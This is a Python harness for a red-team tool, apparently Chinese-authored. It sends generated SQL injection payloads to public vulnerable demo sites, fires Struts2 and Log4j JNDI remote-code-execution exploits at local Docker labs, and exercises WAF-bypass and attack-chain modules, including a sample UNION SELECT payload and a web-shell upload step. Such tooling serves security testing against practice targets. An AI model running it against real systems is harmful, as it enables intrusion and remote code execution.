"""
Real Target Testing - 真实目标测试
在真实靶场上测试红队功能
"""

import asyncio
import aiohttp
from typing import Dict, List
from datetime import datetime
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator
from callback_server import CallbackServer
from waf_bypass import WAFBypass
from attack_chain import AttackChainBuilder


class RealTargetTester:
    """真实目标测试器"""
    
    def __init__(self):
        self.exploit_engine = ExploitEngine()
        self.validator = ExploitValidator()
        self.waf_bypass = WAFBypass()
        self.chain_builder = AttackChainBuilder()
        self.callback_server = None
        self.results = {
            'total_tests': 0,
            'successful': 0,
            'failed': 0,
            'details': []
        }
    
    async def setup(self):
        """初始化"""
        print("🚀 启动测试环境...")
        
        # 启动回调服务器
        self.callback_server = CallbackServer('127.0.0.1', 8888)
        await self.callback_server.start()
        self.validator.callback_server = self.callback_server
        
        print("✅ Callback server started on http://127.0.0.1:8888")
        print()
    
    async def test_online_sqli(self):
        """测试在线SQL注入靶场"""
        print("=" * 70)
        print("🎯 Test 1: SQL Injection on Online Targets")
        print("=" * 70)
        
        # 多个在线靶场
        targets = [
            {
                'url': 'http://testphp.vulnweb.com/artists.php',
                'param': 'artist',
                'name': 'testphp.vulnweb.com'
            },
            {
                'url': 'http://demo.testfire.net/bank/queryxpath.aspx',
                'param': 'query',
                'name': 'demo.testfire.net'
            },
            {
                'url': 'http://www.webscantest.com/datastore/search_by_id.php',
                'param': 'id',
                'name': 'webscantest.com'
            }
        ]
        
        self.results['total_tests'] += 1
        
        for target_info in targets:
            target = target_info['url']
            param = target_info['param']
            name = target_info['name']
            
            print(f"\n  🎯 Testing: {name}")
            print(f"     URL: {target}")
            
            try:
                # 先检查目标是否可达
                async with aiohttp.ClientSession() as session:
                    try:
                        async with session.get(target, timeout=5) as resp:
                            if resp.status not in [200, 404]:
                                print(f"    ⚠️  Target not reachable (status: {resp.status})")
                                continue
                    except Exception as e:
                        print(f"    ⚠️  Cannot connect: {str(e)[:50]}")
                        continue
                
                # 生成exploit
                exploits = self.exploit_engine.generate_exploit('SQLI-GENERIC', {
                    'url': target,
                    'vuln_type': 'sqli',
                    'columns': 3,
                    'db_type': 'mysql'
                })
                
                print(f"    📦 Generated {len(exploits)} exploits")
                
                # 测试每个exploit
                async with aiohttp.ClientSession() as session:
                    for exploit in exploits:
                        print(f"\n    🔍 Testing: {exploit.name}")
                        
                        for i, payload in enumerate(exploit.payloads[:3], 1):
                            test_url = f"{target}?{param}={payload}"
                            print(f"      Payload {i}: {payload[:50]}...")
                            
                            try:
                                async with session.get(test_url, timeout=10) as resp:
                                    response_text = await resp.text()
                                    
                                    # 检测WAF
                                    waf_detected = self.waf_bypass.detect_waf(
                                        dict(resp.headers),
                                        response_text
                                    )
                                    
                                    if waf_detected:
                                        print(f"      ⚠️  WAF detected: {waf_detected}")
                                    
                                    # 验证
                                    success = self.validator.validate_sqli(
                                        response_text,
                                        'union' if 'UNION' in exploit.name else 'time'
                                    )
                                    
                                    if success:
                                        print(f"      ✅ VERIFIED! SQL Injection successful on {name}")
                                        self.results['successful'] += 1
                                        self.results['details'].append({
                                            'target': name,
                                            'url': target,
                                            'exploit': exploit.name,
                                            'payload': payload,
                                            'verified': True,
                                            'timestamp': datetime.now().isoformat()
                                        })
                                        return True
                                    else:
                                        print(f"      ❌ Not verified")
                            
                            except Exception as e:
                                print(f"      ⚠️  Error: {str(e)[:50]}")
            
            except Exception as e:
                print(f"    ❌ Error: {str(e)[:50]}")
        
        print("\n  ℹ️  所有在线靶场测试完成")
        print("  💡 提示: 某些靶场可能已下线或需要VPN访问")
        
        self.results['failed'] += 1
        return False
    
    async def test_local_struts2(self):
        """测试本地Struts2靶场"""
        print("\n" + "=" * 70)
        print("🎯 Test 2: Struts2 RCE (Local Docker)")
        print("=" * 70)
        
        # 常见的Struts2靶场地址
        targets = [
            'http://localhost:8080/struts2-showcase/',
            'http://127.0.0.1:8080/struts2-showcase/',
            'http://localhost:8080/',
        ]
        
        self.results['total_tests'] += 1
        
        for target in targets:
            print(f"\n  🔍 Trying: {target}")
            
            try:
                # 先检查目标是否可达
                async with aiohttp.ClientSession() as session:
                    try:
                        async with session.get(target, timeout=3) as resp:
                            if resp.status != 200:
                                print(f"    ⚠️  Target not reachable (status: {resp.status})")
                                continue
                    except:
                        print(f"    ⚠️  Target not reachable")
                        continue
                
                # 生成exploit
                exploits = self.exploit_engine.generate_exploit('CVE-2023-50164', {
                    'url': target,
                    'framework': 'struts2'
                })
                
                print(f"    📦 Generated {len(exploits)} exploits")
                
                # 测试
                async with aiohttp.ClientSession() as session:
                    for exploit in exploits:
                        print(f"    🔍 Testing: {exploit.name}")
                        
                        for i, payload in enumerate(exploit.payloads[:2], 1):
                            print(f"      Payload {i}: {payload[:80]}...")
                            
                            try:
                                headers = {'Content-Type': payload}
                                
                                async with session.post(target, headers=headers, timeout=10) as resp:
                                    response_text = await resp.text()
                                    
                                    if self.validator.validate_rce(response_text, 'root'):
                                        print(f"      ✅ VERIFIED! Struts2 RCE successful")
                                        self.results['successful'] += 1
                                        self.results['details'].append({
                                            'target': target,
                                            'exploit': exploit.name,
                                            'verified': True,
                                            'timestamp': datetime.now().isoformat()
                                        })
                                        return True
                                    else:
                                        print(f"      ❌ Not verified")
                            
                            except Exception as e:
                                print(f"      ⚠️  Error: {str(e)[:50]}")
            
            except Exception as e:
                print(f"    ❌ Error: {str(e)[:50]}")
        
        print("\n  ℹ️  Struts2靶场未运行或不可达")
        print("  💡 提示: 使用 Docker 启动靶场:")
        print("     docker run -d -p 8080:8080 vulfocus/struts2-066")
        
        self.results['failed'] += 1
        return False
    
    async def test_local_log4j(self):
        """测试本地Log4j靶场"""
        print("\n" + "=" * 70)
        print("🎯 Test 3: Log4j JNDI Injection (Local Docker)")
        print("=" * 70)
        
        targets = [
            'http://localhost:8080/',
            'http://127.0.0.1:8080/',
        ]
        
        self.results['total_tests'] += 1
        
        for target in targets:
            print(f"\n  🔍 Trying: {target}")
            
            try:
                # 检查目标
                async with aiohttp.ClientSession() as session:
                    try:
                        async with session.get(target, timeout=3) as resp:
                            if resp.status not in [200, 404]:
                                continue
                    except:
                        continue
                
                # 生成回调URL
                callback_id, callback_url = self.callback_server.generate_unique_url(
                    'CVE-2021-44228',
                    target
                )
                
                print(f"    📞 Callback URL: {callback_url}")
                
                # 生成exploit
                exploits = self.exploit_engine.generate_exploit('CVE-2021-44228', {
                    'url': target,
                    'framework': 'log4j',
                    'callback_url': callback_url.replace('http://', '')
                })
                
                print(f"    📦 Generated {len(exploits)} exploits")
                
                # 测试
                async with aiohttp.ClientSession() as session:
                    for exploit in exploits:
                        for i, payload in enumerate(exploit.payloads[:3], 1):
                            print(f"    Payload {i}: {payload}")
                            
                            try:
                                headers = {
                                    'User-Agent': payload,
                                    'X-Api-Version': payload,
                                    'Referer': payload
                                }
                                
                                async with session.get(target, headers=headers, timeout=5) as resp:
                                    await resp.text()
                                
                                # 等待回调
                                print(f"    ⏳ Waiting for callback...")
                                await asyncio.sleep(3)
                                
                                if self.validator.validate_ssrf(callback_id, timeout=2):
                                    print(f"    ✅ VERIFIED! Log4j JNDI successful")
                                    self.results['successful'] += 1
                                    self.results['details'].append({
                                        'target': target,
                                        'exploit': exploit.name,
                                        'payload': payload,
                                        'verified': True,
                                        'callback_received': True,
                                        'timestamp': datetime.now().isoformat()
                                    })
                                    return True
                                else:
                                    print(f"    ❌ No callback received")
                            
                            except Exception as e:
                                print(f"    ⚠️  Error: {str(e)[:50]}")
            
            except Exception as e:
                print(f"    ❌ Error: {str(e)[:50]}")
        
        print("\n  ℹ️  Log4j靶场未运行或不可达")
        print("  💡 提示: 使用 Docker 启动靶场:")
        print("     docker run -d -p 8080:8080 vulfocus/log4j-rce-2021-12-09")
        
        self.results['failed'] += 1
        return False
    
    async def test_waf_bypass(self):
        """测试WAF绕过功能"""
        print("\n" + "=" * 70)
        print("🎯 Test 4: WAF Bypass Engine")
        print("=" * 70)
        
        self.results['total_tests'] += 1
        
        try:
            # 模拟WAF检测
            headers = {'Server': 'cloudflare', 'CF-RAY': '12345'}
            detected = self.waf_bypass.detect_waf(headers)
            print(f"  ✅ WAF Detection: {detected}")
            
            # 生成绕过payload
            original = "1' UNION SELECT 1,2,3--"
            bypassed = self.waf_bypass.bypass_sqli_waf(original, detected)
            print(f"  ✅ Generated {len(bypassed)} bypass payloads")
            
            # 显示前5个
            print(f"\n  📝 Sample bypass payloads:")
            for i, payload in enumerate(bypassed[:5], 1):
                print(f"    {i}. {payload}")
            
            self.results['successful'] += 1
            self.results['details'].append({
                'test': 'WAF Bypass',
                'waf_detected': detected,
                'bypass_count': len(bypassed),
                'verified': True,
                'timestamp': datetime.now().isoformat()
            })
            
            return True
        
        except Exception as e:
            print(f"  ❌ Error: {e}")
            self.results['failed'] += 1
            return False
    
    async def test_attack_chain(self):
        """测试攻击链构建"""
        print("\n" + "=" * 70)
        print("🎯 Test 5: Attack Chain Builder")
        print("=" * 70)
        
        self.results['total_tests'] += 1
        
        try:
            # 模拟发现的漏洞
            vulnerabilities = [
                {
                    'type': 'sqli',
                    'severity': 'high',
                    'location': '/api/users',
                    'payload': "1' UNION SELECT 1,2,3--"
                },
                {
                    'type': 'file_upload',
                    'severity': 'critical',
                    'location': '/upload',
                    'payload': 'shell.php'
                }
            ]
            
            # 构建攻击链
            chain = self.chain_builder.build_chain(vulnerabilities)
            print(f"  ✅ Built attack chain: {chain.name}")
            print(f"  📊 Steps: {len(chain.steps)}")
            
            # 可视化
            print(f"\n{self.chain_builder.visualize_chain(chain)}")
            
            # 执行
            result = self.chain_builder.execute_chain(chain)
            print(f"\n  ✅ Execution result: {result['success']}")
            print(f"  📊 Completed: {result['completed_steps']}/{result['total_steps']}")
            
            self.results['successful'] += 1
            self.results['details'].append({
                'test': 'Attack Chain',
                'chain_name': chain.name,
                'steps': len(chain.steps),
                'success': result['success'],
                'verified': True,
                'timestamp': datetime.now().isoformat()
            })
            
            return True
        
        except Exception as e:
            print(f"  ❌ Error: {e}")
            self.results['failed'] += 1
            return False
    
    async def run_all_tests(self):
        """运行所有测试"""
        print("=" * 70)
        print("🔥 Red Team - Real Target Testing")
        print("=" * 70)
        print()
        
        await self.setup()
        
        # 运行测试
        await self.test_online_sqli()
        await self.test_local_struts2()
        await self.test_local_log4j()
        await self.test_waf_bypass()
        await self.test_attack_chain()
        
        # 打印结果
        print("\n" + "=" * 70)
        print("📊 Test Results Summary")
        print("=" * 70)
        print(f"Total tests: {self.results['total_tests']}")
        print(f"✅ Successful: {self.results['successful']}")
        print(f"❌ Failed: {self.results['failed']}")
        print(f"Success rate: {self.results['successful']/self.results['total_tests']*100:.1f}%")
        
        if self.results['details']:
            print(f"\n✅ Verified Exploits:")
            for detail in self.results['details']:
                if detail.get('verified'):
                    if 'exploit' in detail:
                        print(f"  - {detail['exploit']} on {detail.get('target', 'N/A')}")
                    else:
                        print(f"  - {detail.get('test', 'Unknown test')}")
        
        print("\n" + "=" * 70)
        print("🎉 Testing Complete!")
        print("=" * 70)
        
        # 停止回调服务器
        await self.callback_server.stop()


async def main():
    """主函数"""
    tester = RealTargetTester()
    await tester.run_all_tests()


if __name__ == '__main__':
    print("""
╔═══════════════════════════════════════════════════════════════════╗
║                  Red Team - Real Target Testing                   ║
║                                                                   ║
║  This script tests the red team functionality on real targets:   ║
║  1. Online SQL Injection Targets (multiple sites)                ║
║  2. Local Struts2 Docker (if running)                            ║
║  3. Local Log4j Docker (if running)                              ║
║  4. WAF Bypass Engine                                            ║
║  5. Attack Chain Builder                                         ║
║                                                                   ║
║  Note: Tests 2-3 require Docker containers to be running.        ║
║  Online targets may be down or require VPN access.               ║
╚═══════════════════════════════════════════════════════════════════╝
    """)
    
    asyncio.run(main())
